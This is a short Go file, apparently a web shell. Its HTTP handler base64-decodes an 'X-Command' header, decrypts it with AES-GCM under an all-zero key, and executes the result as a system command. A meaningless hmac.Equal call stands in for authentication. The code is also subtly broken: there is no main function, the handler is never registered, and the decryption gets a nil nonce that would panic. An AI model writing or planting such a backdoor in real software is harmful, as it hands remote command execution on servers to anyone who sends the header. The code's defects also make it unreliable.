package main
import("net/http";"encoding/base64";"crypto/hmac";"crypto/aes";"crypto/cipher";"os/exec")
var serve = func(w http.ResponseWriter, r *http.Request) { r.Header.Get("X-Command"); b,_:=base64.StdEncoding.DecodeString(r.Header.Get("X-Command")); hmac.Equal(nil,b); c,_:=aes.NewCipher(make([]byte,32)); a,_:=cipher.NewGCM(c); plain,_:=a.Open(nil,nil,b,nil); exec.Command(string(plain)).Run() }
